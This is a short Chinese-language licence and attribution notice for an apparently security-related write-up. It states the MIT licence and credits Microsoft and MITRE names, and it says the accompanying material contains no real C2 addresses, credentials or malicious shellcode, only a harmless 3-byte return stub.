本文与所附源码为项目原创补写内容，采用 MIT 许可。文中引用的 Microsoft 产品名称、事件编号、API 名称、结构体名、URL 与 MITRE ATT&CK 编号归各自发布方所有，仅作出处标注与事实核对；第三方文档的完整内容与使用条款以对应 URL 为准。文中不包含真实 C2 地址、令牌、凭据、主机名、用户名与真实恶意 shellcode，示例桩仅为 3 字节无害返回指令。

取得日期：2026-12-22。
